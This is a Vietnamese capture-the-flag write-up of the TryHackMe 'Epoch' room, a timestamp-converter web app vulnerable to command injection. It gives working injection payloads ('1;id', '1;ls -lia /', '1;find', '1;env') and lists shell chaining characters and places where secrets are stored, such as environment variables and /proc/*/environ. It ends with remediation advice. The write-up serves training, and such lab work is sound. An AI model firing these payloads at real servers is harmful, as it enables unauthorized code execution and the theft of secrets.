# ⏳ Epoch — TryHackMe Write-up

> **Chủ đề:** Command Injection
> **Độ khó:** Easy
> **Nền tảng:** [TryHackMe](https://tryhackme.com/)
> **Tác giả write-up:** Dương Quang Dũng
> **Ngày:** 15/12/2026

---

## 📌 Tóm tắt (TL;DR)

Ứng dụng là một công cụ **"Epoch to UTC convertor"** — nhận timestamp UNIX người dùng nhập rồi chuyển sang ngày giờ. Theo mô tả, website chỉ **chuyển input thẳng cho một chương trình command-line** (`date`) ở phía server mà không lọc → dẫn tới lỗ hổng **Command Injection**.

Bằng cách thêm `;` theo sau input, ta nối thêm lệnh tuỳ ý và được server thực thi. Flag không nằm trên filesystem mà được dev cất trong **biến môi trường**, nên payload `;env` sẽ để lộ flag.

```text
Payload lấy flag:
1;env
```

---

## 🗺️ Mục lục

1. [Mô tả bài & Khởi động máy](#1--mô-tả-bài--khởi-động-máy)
2. [Phân tích ứng dụng](#2--phân-tích-ứng-dụng)
3. [Xác định lỗ hổng — Command Injection](#3--xác-định-lỗ-hổng--command-injection)
4. [Khai thác](#4--khai-thác)
5. [Lấy Flag](#5--lấy-flag)
6. [Bài học & Cách phòng chống](#6--bài-học--cách-phòng-chống)

---

## 1. 🚀 Mô tả bài & Khởi động máy

Đề bài gợi ý rõ: website chỉ là lớp vỏ, nó **truyền input của bạn thẳng cho một chương trình command-line** của Linux để xử lý. Đây là dấu hiệu kinh điển của **Command Injection**.

![Room Epoch](images/epoch-01-room.png)

Thông tin máy mục tiêu:

| Mục | Giá trị |
|-----|---------|
| Title | Epoch |
| Target IP | `10.48.157.244` |
| URL | `http://10.48.157.244` |

---

## 2. 🧩 Phân tích ứng dụng

Truy cập trang web thấy một ô input **"Epoch to UTC convertor ⏳"**: nhập một timestamp, bấm **Convert**, server trả về ngày giờ UTC tương ứng.

Về bản chất, phía server gần như đang chạy:

```bash
date -d @<user_input>
```

Vì `<user_input>` được ghép thẳng vào lệnh shell và không được sanitize, ta có thể **chèn thêm lệnh** bằng các ký tự nối lệnh của shell (`;`, `&&`, `|`, `` ` ``, `$()`).

---

## 3. 🎯 Xác định lỗ hổng — Command Injection

Kiểm tra giả thuyết bằng payload đơn giản nhất — nối lệnh `id` sau một timestamp hợp lệ:

```text
1;id
```

![Payload ;id](images/epoch-02-id.png)

Kết quả trả về **hai dòng**: dòng đầu là output của `date` (`Thu Jan 1 00:00:01 UTC 1970`), dòng sau là output của lệnh `id` đã được chèn:

```text
Thu Jan  1 00:00:01 UTC 1970
uid=1000(challenge) gid=1000(challenge) groups=1000(challenge)
```

✅ Lệnh `id` được thực thi → xác nhận **Command Injection**. Ta đang chạy với quyền user `challenge` (uid 1000).

---

## 4. 💥 Khai thác

Có RCE rồi, bước tiếp theo là **liệt kê hệ thống** để tìm flag. Thử list toàn bộ thư mục gốc:

```text
1;ls -lia /
```

![Payload ls -lia /](images/epoch-03-ls.png)

Server trả về nội dung `/` (thấy cả `.dockerenv` → ta đang ở trong **container Docker**, và file `go1.15.7.linux-amd64.tar.gz` → app viết bằng Go):

```text
total 118252
... .dockerenv
... bin -> usr/bin
... go1.15.7.linux-amd64.tar.gz
... home
... root
... tmp
... usr
... var
```

> 🔎 **Điểm khó của bài:** mình đã `ls -lia` ở rất nhiều nơi (`/`, `/home`, `/tmp`, `/root`...) nhưng **không thấy file flag** nào cả. Flag không nằm trên filesystem.

Một số lệnh recon hữu ích khi "truy tìm" trong trường hợp này:

```text
1;ls -lia /home /tmp /var/www
1;cat /home/*/flag* 2>/dev/null
1;find / -iname "*flag*" 2>/dev/null
1;env
```

---

## 5. 🚩 Lấy Flag

Vì không có file flag, hướng đi đúng là: **dev thường cất flag trong biến môi trường** (environment variables) — đặc biệt với app chạy trong container. Dump biến môi trường:

```text
1;env
```

Trong output `env` có chứa flag của challenge:

```text
FLAG=THM{****************}
```

> 🎉 Hoàn thành: khai thác Command Injection để RCE, rồi đọc biến môi trường chứa flag thay vì tìm trên ổ đĩa.

---

## 6. 🛡️ Bài học & Cách phòng chống

### Về kỹ thuật khai thác
- Mọi chức năng truyền input người dùng cho shell/command-line đều tiềm ẩn **Command Injection**. Các ký tự nối lệnh cần thử: `;`, `&&`, `||`, `|`, `` `cmd` ``, `$(cmd)`, xuống dòng (`%0a`).
- Khi **không tìm thấy flag trên filesystem**, đừng quên các nơi lưu trữ "phi file": biến môi trường (`env`), tham số process (`/proc/*/environ`, `ps aux`), history file, metadata của container/cloud.
- Thấy `.dockerenv` → đang trong container; để ý secrets được inject qua env vars.

### Về phía phòng thủ (Remediation)
- **Không bao giờ** ghép input người dùng thẳng vào lệnh shell. Nếu cần xử lý timestamp, parse và tính toán trong code, không gọi `date` qua shell.
- Nếu buộc phải gọi lệnh ngoài: dùng API thực thi **không qua shell** và truyền tham số dạng mảng (vd `execve`/`subprocess` với list args, không `shell=True`), kèm **allowlist** ký tự đầu vào (ở đây chỉ cho phép chữ số).
- Không lưu secret/flag nhạy cảm trong biến môi trường của tiến trình dễ bị RCE; chạy service với quyền tối thiểu.

---

<div align="center">

**— Hết write-up —**

*Made with ☕ by Dương Quang Dũng*

</div>
